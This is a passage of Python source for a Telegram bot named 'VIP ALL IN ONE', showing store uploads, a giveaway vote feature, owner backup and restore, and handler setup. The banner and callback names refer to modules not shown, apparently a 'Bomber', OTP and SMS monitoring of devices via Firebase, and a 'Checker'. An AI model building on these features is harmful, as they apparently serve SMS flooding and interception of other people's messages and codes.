async def store_document_handler(update, context, msg, user_id) -> bool:
    """Admin uploads a file into store stock after meta step."""
    if context.user_data.get("store_flow") != "admin_file_stock_upload":
        return False
    if user_id not in ADMIN_IDS:
        context.user_data.pop("store_flow", None)
        return True
    doc = msg.document
    if not doc:
        await msg.reply_text("Document bhejo.")
        return True
    pid = int(context.user_data.get("store_file_stock_pid") or 0)
    plid = int(context.user_data.get("store_file_stock_plid") or 0)
    if pid <= 0 or plid <= 0:
        context.user_data.pop("store_flow", None)
        await msg.reply_text("Meta missing — ADD FILE STOCK again.")
        return True
    fn = os.path.basename(doc.file_name or f"stock_{uuid.uuid4().hex[:8]}")
    safe = re.sub(r"[^\w.\-]+", "_", fn)[:80]
    dest_dir = os.path.join(STORE_STOCK_DIR, str(pid), str(plid))
    os.makedirs(dest_dir, exist_ok=True)
    dest = os.path.join(dest_dir, f"{uuid.uuid4().hex[:10]}_{safe}")
    try:
        tg_file = await context.bot.get_file(doc.file_id)
        await tg_file.download_to_drive(custom_path=dest)
    except Exception as e:
        await msg.reply_text(f"Download failed: {e}")
        return True
    conn = _store_conn()
    conn.execute(
        "INSERT INTO store_stock(product_id,plan_id,key_code,is_used,file_path,file_name) VALUES(?,?,?,0,?,?)",
        (pid, plid, f"FILE:{safe}", dest, safe),
    )
    conn.commit()
    left = conn.execute(
        "SELECT COUNT(*) FROM store_stock WHERE plan_id=? AND is_used=0", (plid,)
    ).fetchone()[0]
    conn.close()
    # keep flow open for more uploads of same plan
    await msg.reply_text(
        f"{_store_frame('FILE STOCK ADDED')}\n\n"
        f"<code>{html_escape(safe)}</code>\n"
        f"Product {pid} · Plan {plid}\n"
        f"Units left: <b>{left}</b>\n\n"
        f"Same plan pe aur files bhejo, ya CANCEL.",
        parse_mode="HTML",
        reply_markup=InlineKeyboardMarkup(
            [
                [styled_button("DONE", "store_admin", icon="check")],
                [styled_button("CANCEL", "store_admin", icon="cross")],
            ]
        ),
    )
    return True




# ============================================================
# VOTE / GIVEAWAY SECTION (VIP ALL IN ONE)
# Credits: VIP ALL IN ONE
# ============================================================
VOTE_DATA_FILE = os.getenv("VOTE_DATA_FILE", "vip_vote_data.json")
_vote_lock = asyncio.Lock()


def _vote_load() -> dict:
    try:
        with open(VOTE_DATA_FILE, "r", encoding="utf-8") as fh:
            d = json.load(fh)
        if isinstance(d, dict):
            return d
    except Exception:
        pass
    return {"giveaways": {}, "users": {}}


def _vote_save(d: dict):
    try:
        with open(VOTE_DATA_FILE, "w", encoding="utf-8") as fh:
            json.dump(d, fh, ensure_ascii=False, indent=2)
    except Exception as e:
        logger.warning("vote save: %s", e)


def vote_menu_kb(uid: int = 0):
    rows = [
        [styled_button("CREATE GIVEAWAY", "vote_create", icon="tada")],
        [styled_button("MY GIVEAWAYS", "vote_mine", icon="chart")],
        [styled_button("JOIN WITH CODE", "vote_join_code", icon="key")],
    ]
    if uid in ADMIN_IDS:
        rows.append([styled_button("VOTE ADMIN", "vote_admin", icon="crown")])
    rows.append([styled_button("MAIN MENU", "main_home", icon="back")])
    return InlineKeyboardMarkup(rows)


async def vote_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id if q.from_user else 0
    data = q.data or ""

    if data in ("mode_vote", "vote_home"):
        set_mode(uid, "vote")
        await _safe_edit_callback_message(q, 
            f"{pe('tada')} <b>VOTE / GIVEAWAY</b>\n\n"
            f"Create giveaways, collect votes, leaderboard.\n\n"
            f"{pe('shield')} <b>VIP ALL IN ONE</b>",
            parse_mode="HTML",
            reply_markup=vote_menu_kb(uid),
        )
        return

    if data == "vote_create":
        context.user_data["vote_flow"] = "create_title"
        await _safe_edit_callback_message(q, 
            f"{pe('tada')} <b>CREATE GIVEAWAY</b>\n\nTitle bhejo:",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(
                [[styled_button("CANCEL", "vote_home", icon="cross")]]
            ),
        )
        return

    if data == "vote_mine":
        d = _vote_load()
        mine = [
            (gid, g)
            for gid, g in (d.get("giveaways") or {}).items()
            if int(g.get("owner", 0)) == uid
        ]
        if not mine:
            await _safe_edit_callback_message(q, 
                f"{pe('warn')} No giveaways yet.",
                parse_mode="HTML",
                reply_markup=vote_menu_kb(uid),
            )
            return
        lines = [f"{pe('chart')} <b>MY GIVEAWAYS</b>\n"]
        rows = []
        for gid, g in mine[:20]:
            lines.append(
                f"• <code>{gid}</code> — {html_escape(g.get('title', '?'))} · votes {len(g.get('votes') or {})}"
            )
            rows.append(
                [InlineKeyboardButton(f"{gid}", callback_data=f"vote_view:{gid}")]
            )
        rows.append([styled_button("BACK", "vote_home", icon="back")])
        await _safe_edit_callback_message(q, 
            "\n".join(lines),
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(rows),
        )
        return

    if data.startswith("vote_view:"):
        gid = data.split(":", 1)[1]
        d = _vote_load()
        g = (d.get("giveaways") or {}).get(gid)
        if not g:
            await q.answer("Not found", show_alert=True)
            return
        votes = g.get("votes") or {}
        ranked = sorted(votes.items(), key=lambda x: -int(x[1]))[:10]
        board = (
            "\n".join(
                f"{i}. <code>{u}</code> — <b>{v}</b>"
                for i, (u, v) in enumerate(ranked, 1)
            )
            or "—"
        )
        kb = [[InlineKeyboardButton("VOTE +1", callback_data=f"vote_cast:{gid}")]]
        if int(g.get("owner", 0)) == uid or uid in ADMIN_IDS:
            kb.append(
                [InlineKeyboardButton("END", callback_data=f"vote_end:{gid}")]
            )
        kb.append([styled_button("BACK", "vote_mine", icon="back")])
        await _safe_edit_callback_message(q, 
            f"{pe('tada')} <b>{html_escape(g.get('title', 'Giveaway'))}</b>\n"
            f"Code: <code>{gid}</code>\n"
            f"Status: <b>{html_escape(g.get('status', 'active'))}</b>\n\n"
            f"<b>Leaderboard</b>\n{board}",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(kb),
        )
        return

    if data.startswith("vote_cast:"):
        gid = data.split(":", 1)[1]
        async with _vote_lock:
            d = _vote_load()
            g = (d.get("giveaways") or {}).get(gid)
            if not g or g.get("status") != "active":
                await q.answer("Closed / missing", show_alert=True)
                return
            votes = g.setdefault("votes", {})
            key = str(uid)
            votes[key] = int(votes.get(key, 0)) + 1
            g["votes"] = votes
            d["giveaways"][gid] = g
            _vote_save(d)
        await q.answer(f"Vote recorded! Total: {votes[key]}")
        q.data = f"vote_view:{gid}"
        await vote_callback(update, context)
        return

    if data.startswith("vote_end:"):
        gid = data.split(":", 1)[1]
        async with _vote_lock:
            d = _vote_load()
            g = (d.get("giveaways") or {}).get(gid)
            if not g:
                await q.answer("Missing", show_alert=True)
                return
            if int(g.get("owner", 0)) != uid and uid not in ADMIN_IDS:
                await q.answer("Owner only", show_alert=True)
                return
            g["status"] = "ended"
            d["giveaways"][gid] = g
            _vote_save(d)
        await _safe_edit_callback_message(q, 
            f"{pe('check')} Giveaway <code>{gid}</code> ended.",
            parse_mode="HTML",
            reply_markup=vote_menu_kb(uid),
        )
        return

    if data == "vote_join_code":
        context.user_data["vote_flow"] = "join_code"
        await _safe_edit_callback_message(q, 
            f"{pe('key')} Giveaway code bhejo:",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(
                [[styled_button("CANCEL", "vote_home", icon="cross")]]
            ),
        )
        return

    if data == "vote_admin" and uid in ADMIN_IDS:
        d = _vote_load()
        n = len(d.get("giveaways") or {})
        await _safe_edit_callback_message(q, 
            f"{pe('crown')} <b>VOTE ADMIN</b>\n\nTotal giveaways: <b>{n}</b>",
            parse_mode="HTML",
            reply_markup=vote_menu_kb(uid),
        )
        return


async def handle_vote_text(update: Update, context: ContextTypes.DEFAULT_TYPE) -> bool:
    flow = context.user_data.get("vote_flow")
    if not flow:
        return False
    msg = update.message
    if not msg or not msg.text:
        return False
    uid = msg.from_user.id if msg.from_user else 0
    text = msg.text.strip()

    if flow == "create_title":
        context.user_data["vote_flow"] = None
        gid = "G" + "".join(
            random.choices("ABCDEFGHJKLMNPQRSTUVWXYZ23456789", k=6)
        )
        async with _vote_lock:
            d = _vote_load()
            d.setdefault("giveaways", {})[gid] = {
                "title": text[:80],
                "owner": uid,
                "status": "active",
                "votes": {},
                "created_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            }
            _vote_save(d)
        await msg.reply_text(
            f"{pe('tada')} <b>Giveaway created</b>\n\n"
            f"Title: {html_escape(text[:80])}\n"
            f"Code: <code>{gid}</code>\n\n"
            f"Share code · users join & vote.",
            parse_mode="HTML",
            reply_markup=vote_menu_kb(uid),
        )
        return True

    if flow == "join_code":
        context.user_data["vote_flow"] = None
        gid = text.strip().upper()
        d = _vote_load()
        g = (d.get("giveaways") or {}).get(gid)
        if not g or g.get("status") != "active":
            await msg.reply_text(
                f"{pe('cross')} Invalid / ended code.",
                parse_mode="HTML",
                reply_markup=vote_menu_kb(uid),
            )
            return True
        await msg.reply_text(
            f"{pe('tada')} <b>{html_escape(g.get('title', 'Giveaway'))}</b>\n"
            f"Code: <code>{gid}</code>",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(
                [
                    [InlineKeyboardButton("VOTE +1", callback_data=f"vote_cast:{gid}")],
                    [InlineKeyboardButton("LEADERBOARD", callback_data=f"vote_view:{gid}")],
                    [styled_button("BACK", "vote_home", icon="back")],
                ]
            ),
        )
        return True
    return False



# ============================================================
# OWNER MANUAL BACKUP — JSON + SQLITE DATABASES
# Creates a timestamped archive inside the Railway Volume and sends it to owner.
# ============================================================
BACKUP_DIR = os.path.join(DATA_DIR, "backups")
os.makedirs(BACKUP_DIR, exist_ok=True)


async def backup_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    message = update.effective_message
    user = update.effective_user
    if not message or not user:
        return
    if not is_owner(user.id):
        await message.reply_text("⛔ Only the bot owner can create backups.")
        return

    stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    archive_path = os.path.join(BACKUP_DIR, f"vip_bot_backup_{stamp}.zip")
    sqlite_extensions = (".db", ".sqlite", ".sqlite3")
    included = []
    skipped = []

    try:
        with tempfile.TemporaryDirectory(prefix="vip_backup_") as temp_dir:
            with zipfile.ZipFile(archive_path, "w", compression=zipfile.ZIP_DEFLATED) as archive:
                for root, dirs, files in os.walk(DATA_DIR):
                    # Never include old backups inside a new backup.
                    dirs[:] = [d for d in dirs if d != "backups" and d != "__pycache__"]
                    for filename in files:
                        source = os.path.join(root, filename)
                        relative = os.path.relpath(source, DATA_DIR)
                        lower = filename.lower()
                        if not (lower.endswith(".json") or lower.endswith(sqlite_extensions)):
                            continue
                        if lower.endswith(sqlite_extensions):
                            snapshot = os.path.join(temp_dir, str(len(included)) + "_" + filename)
                            try:
                                src_conn = sqlite3.connect(source, timeout=30)
                                dst_conn = sqlite3.connect(snapshot)
                                try:
                                    src_conn.backup(dst_conn)
                                finally:
                                    dst_conn.close()
                                    src_conn.close()
                                archive.write(snapshot, arcname=relative)
                                included.append(relative)
                            except Exception as db_error:
                                skipped.append(f"{relative}: {db_error}")
                                try:
                                    if os.path.exists(snapshot):
                                        os.remove(snapshot)
                                except OSError:
                                    pass
                        else:
                            try:
                                archive.write(source, arcname=relative)
                                included.append(relative)
                            except OSError as file_error:
                                skipped.append(f"{relative}: {file_error}")

                manifest = (
                    "VIP ALL IN ONE BOT BACKUP\n"
                    f"Created: {datetime.now().isoformat(timespec='seconds')}\n"
                    f"Files included: {len(included)}\n"
                    + "\n".join(included)
                    + ("\n\nSkipped:\n" + "\n".join(skipped) if skipped else "")
                )
                archive.writestr("BACKUP_MANIFEST.txt", manifest)

        if not included:
            await message.reply_text("⚠️ Backup archive created, but no JSON or SQLite files were found.")
            return

        size_mb = os.path.getsize(archive_path) / (1024 * 1024)
        caption = (
            "🔐 <b>VIP BOT BACKUP CREATED</b>\n\n"
            f"📁 Files: <b>{len(included)}</b>\n"
            f"💾 Size: <b>{size_mb:.2f} MB</b>\n"
            f"🕒 Time: <code>{stamp}</code>\n\n"
            "A copy is saved in the Railway Volume: <code>/app/data/backups</code>."
        )
        with open(archive_path, "rb") as backup_file:
            await message.reply_document(
                document=backup_file,
                filename=os.path.basename(archive_path),
                caption=caption,
                parse_mode="HTML",
            )
    except Exception as exc:
        logger.exception("Manual backup failed")
        await message.reply_text(f"❌ Backup failed: {html_escape(str(exc)[:500])}")



# ============================================================
# OWNER RESTORE — /addbackup  (upload a previous /backup zip)
# Restores JSON + SQLite into DATA_DIR so redeploy keeps old data.
# ============================================================
RESTORE_PENDING_KEY = "restore_backup_pending"


async def addbackup_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Owner only: start restore flow — next document should be backup zip."""
    message = update.effective_message
    user = update.effective_user
    if not message or not user:
        return
    if not is_owner(user.id):
        await message.reply_text("⛔ Only the bot owner can restore backups.")
        return
    context.user_data[RESTORE_PENDING_KEY] = True
    await message.reply_text(
        "📦 <b>RESTORE BACKUP</b>\n\n"
        "Ab purana <b>/backup</b> wala <code>.zip</code> file bhejo.\n\n"
        "Restore hoga:\n"
        "• users / referrals / keys\n"
        "• firebases / channels\n"
        "• store DB / vote data\n"
        "• hosting / bomber approvals\n"
        "• bans / admins / tickets\n\n"
        "⚠️ Running bot data overwrite ho sakta hai.\n"
        "Cancel: /start",
        parse_mode="HTML",
    )


def _safe_restore_member(name: str) -> bool:
    """Allow only relative paths inside DATA_DIR (no traversal)."""
    if not name or name.startswith("/") or name.startswith("\\"):
        return False
    if ".." in name.replace("\\", "/").split("/"):
        return False
    lower = name.lower()
    if lower.endswith((".json", ".db", ".sqlite", ".sqlite3")):
        return True
    # allow nested paths under known dirs
    base = name.replace("\\", "/").split("/", 1)[0]
    if base in ("inf", "hosted_files", "store_stock_files"):
        return True
    return False


async def restore_backup_from_document(update: Update, context: ContextTypes.DEFAULT_TYPE) -> bool:
    """If owner sent zip after /addbackup, extract into DATA_DIR."""
    if not context.user_data.get(RESTORE_PENDING_KEY):
        return False
    msg = update.message
    user = update.effective_user
    if not msg or not user or not is_owner(user.id):
        return False
    doc = msg.document
    if not doc:
        return False
    fname = (doc.file_name or "").lower()
    if not fname.endswith(".zip"):
        await msg.reply_text("❌ Sirf <code>.zip</code> backup bhejo (jo /backup se bana ho).", parse_mode="HTML")
        return True

    await msg.reply_text("⏳ Backup download + restore shuru...")
    tmp_zip = None
    tmp_dir = None
    restored = []
    skipped = []
    try:
        tmp_dir = tempfile.mkdtemp(prefix="vip_restore_")
        tmp_zip = os.path.join(tmp_dir, "backup.zip")
        tg_file = await context.bot.get_file(doc.file_id)
        await tg_file.download_to_drive(custom_path=tmp_zip)

        with zipfile.ZipFile(tmp_zip, "r") as zf:
            members = [m for m in zf.namelist() if not m.endswith("/")]
            for member in members:
                # normalize
                rel = member.replace("\\", "/").lstrip("/")
                if rel == "BACKUP_MANIFEST.txt":
                    continue
                if not _safe_restore_member(rel):
                    skipped.append(f"{rel} (blocked)")
                    continue
                dest = os.path.join(DATA_DIR, rel)
                dest_parent = os.path.dirname(dest)
                os.makedirs(dest_parent, exist_ok=True)
                lower = rel.lower()
                try:
                    if lower.endswith((".db", ".sqlite", ".sqlite3")):
                        # extract to temp then sqlite backup into place (safer for open DBs)
                        extract_path = os.path.join(tmp_dir, "db_" + os.path.basename(rel))
                        with zf.open(member) as src, open(extract_path, "wb") as out:
                            shutil.copyfileobj(src, out)
                        try:
                            import sqlite3 as _sq
                            # replace destination via offline copy
                            if os.path.exists(dest):
                                try:
                                    os.remove(dest)
                                except OSError:
                                    pass
                            shutil.copy2(extract_path, dest)
                            restored.append(rel)
                        except Exception as db_e:
                            skipped.append(f"{rel}: {db_e}")
                    else:
                        # json / other
                        with zf.open(member) as src, open(dest, "wb") as out:
                            shutil.copyfileobj(src, out)
                        restored.append(rel)
                except Exception as e:
                    skipped.append(f"{rel}: {e}")

        # Reload critical in-memory state from restored files
        global ADMIN_IDS, BANNED_USERS, REQUIRED_CHANNELS, known_users
        global global_fb_list, captcha_enabled, maintenance_mode, feature_maintenance
        try:
            ADMIN_IDS = _load_admin_ids()
        except Exception:
            pass
        try:
            BANNED_USERS = _load_banned_users()
        except Exception:
            pass
        try:
            REQUIRED_CHANNELS = _load_required_channels()
        except Exception:
            pass
        try:
            known_users = _load_user_ids()
        except Exception:
            pass
        try:
            global_fb_list = _load_global_firebases()
            _retag_global_firebases()
        except Exception:
            pass
        try:
            captcha_enabled = _load_captcha_enabled()
        except Exception:
            pass
        try:
            maintenance_mode = _load_maintenance_mode()
            feature_maintenance = _load_feature_maintenance()
        except Exception:
            pass
        # bomber / hosting approved sets if helpers exist
        try:
            if "BOMBER_APPROVED" in globals() and callable(globals().get("_load_bomber_approved")):
                globals()["BOMBER_APPROVED"] = _load_bomber_approved()  # type: ignore
        except Exception:
            pass
        try:
            if callable(globals().get("host_load_data")):
                host_load_data()  # type: ignore
        except Exception:
            pass
        try:
            if callable(globals().get("store_init_db")):
                store_init_db()  # type: ignore
        except Exception:
            pass

        context.user_data.pop(RESTORE_PENDING_KEY, None)
        lines = [
            "✅ <b>RESTORE COMPLETE</b>",
            "",
            f"Restored files: <b>{len(restored)}</b>",
        ]
        for r in restored[:40]:
            lines.append(f"• <code>{html_escape(r)}</code>")
        if len(restored) > 40:
            lines.append(f"… +{len(restored)-40} more")
        if skipped:
            lines.append("")
            lines.append(f"Skipped: <b>{len(skipped)}</b>")
            for s in skipped[:15]:
                lines.append(f"• {html_escape(str(s)[:80])}")
        lines.append("")
        lines.append("💡 Best: process restart / redeploy ke baad bhi data volume pe rahega.")
        await msg.reply_text("\n".join(lines), parse_mode="HTML")
    except Exception as exc:
        logger.exception("restore backup failed")
        context.user_data.pop(RESTORE_PENDING_KEY, None)
        await msg.reply_text(f"❌ Restore failed: {html_escape(str(exc)[:400])}", parse_mode="HTML")
    finally:
        if tmp_dir and os.path.isdir(tmp_dir):
            try:
                shutil.rmtree(tmp_dir, ignore_errors=True)
            except Exception:
                pass
    return True



# ============================================================
# MAIN
# ============================================================
def main():
    global bot_instance
    print("=" * 60)
    print("  VIP ALL IN ONE BOT — Checker + OTP + Store + Vote + Hosting + Bomber")
    print(f"  Token: ...{BOT_TOKEN[-8:]}")
    print(f"  Max Firebases: {MAX_FIREBASES}")
    print(f"  Global FBs: {len(global_fb_list)}")
    print(f"  Force-join: {len(REQUIRED_CHANNELS)}")
    print(f"  Captcha: {'ON' if captcha_enabled else 'OFF'}")
    print(f"  Referral: 1 refer = {REFERRAL_HOURS} hours")
    print(f"  SMS Monitor idle timeout: {SMS_MONITOR_IDLE_TIMEOUT // 60} minutes")
    print(f"  Owner: {OWNER_ID}")
    print(f"  Admins: {sorted(ADMIN_IDS)}")
    print(f"  Banned: {len(BANNED_USERS)}")
    print("=" * 60)

    app = Application.builder().token(BOT_TOKEN).build()
    bot_instance = app.bot

    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("admin", admin_cmd))
    app.add_handler(CommandHandler("redeem", redeem_cmd))
    app.add_handler(CommandHandler("genkey", genkey_cmd))
    app.add_handler(CommandHandler("backup", backup_cmd))
    app.add_handler(CommandHandler("addbackup", addbackup_cmd))
    app.add_handler(CommandHandler("restore", addbackup_cmd))
    app.add_handler(ChatJoinRequestHandler(on_chat_join_request))
    app.add_handler(CallbackQueryHandler(
        admin_callback,
        pattern=r"^admin_"))
    app.add_handler(CallbackQueryHandler(
        ticket_callback,
        pattern=r"^(raise_ticket|admin_tickets|ticket_view:\d+|ticket_reply:\d+|ticket_close:\d+)$"))
    app.add_handler(CallbackQueryHandler(
        generate_number_callback,
        pattern=r"^(generate_number|gen_page:\d+)$"))
    app.add_handler(CallbackQueryHandler(
        gen_pick_callback,
        pattern=r"^gen_pick:.+"))
    app.add_handler(CallbackQueryHandler(
        number_finder_callback,
        pattern=r"^number_finder$"))
    app.add_handler(CallbackQueryHandler(
        mode_and_checker_callback,
        pattern=r"^(main_home|mode_checker|mode_otp|mode_files|redeem_help|chk_menu_|chk_admin_)"))
    app.add_handler(CallbackQueryHandler(
        hosting_callback,
        pattern=r"^(mode_hosting|host_|admin_host_)"))
    app.add_handler(CallbackQueryHandler(
        bomber_callback,
        pattern=r"^(mode_bomber|bomber_|admin_bomber_)"))
    app.add_handler(CallbackQueryHandler(
        store_callback,
        pattern=r"^(mode_store|store_)"))
    app.add_handler(CallbackQueryHandler(
        vote_callback,
        pattern=r"^(mode_vote|vote_)"))
    app.add_handler(CallbackQueryHandler(
        menu_callback,
        pattern=r"^(device_list|menu_back|dev:.+|sms_refresh:.+|sms:.+|smsmon:.+|smsmon_stop:.+|smsmon_stop_all|force_verify|scan_active|scan_fb:\d+|delete_fb:\d+|fbnoop:\d+|noop|devpage:\d+|manage_firebase)$"))
    app.add_handler(MessageHandler(
        filters.TEXT & ~filters.COMMAND & filters.ChatType.PRIVATE,
        text_router))
    app.add_handler(MessageHandler(
        filters.Document.ALL & filters.ChatType.PRIVATE,
        checker_document_handler))
    app.add_error_handler(_telegram_error_handler)

    async def _post_init(application):
        global bot_instance, BOT_USERNAME
        bot_instance = application.bot
        try:
            me = await application.bot.get_me()
            BOT_USERNAME = me.username or "YourBot"
            logger.info("Bot username cached: @%s", BOT_USERNAME)
        except Exception as exc:
            logger.warning("could not cache bot username: %s", exc)
            BOT_USERNAME = "YourBot"
        application.bot_data["maintenance_task"] = asyncio.create_task(
            _maintenance_loop(application.bot))
        application.bot_data["device_refresh_task"] = asyncio.create_task(
            _global_device_refresh_loop())
        application.bot_data["host_guard_task"] = asyncio.create_task(
            host_crash_guard_loop())

    async def _post_stop_with_cleanup(application):
        task = application.bot_data.pop("maintenance_task", None)
        if task and not task.done():
            task.cancel()
            await asyncio.gather(task, return_exceptions=True)
        task = application.bot_data.pop("device_refresh_task", None)
        if task and not task.done():
            task.cancel()
            await asyncio.gather(task, return_exceptions=True)
        task = application.bot_data.pop("host_guard_task", None)
        if task and not task.done():
            task.cancel()
            await asyncio.gather(task, return_exceptions=True)
        await _post_stop(application)

    app.post_init = _post_init
    app.post_shutdown = _post_stop_with_cleanup
    print("Bot running...")
    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)


if __name__ == "__main__":
    main()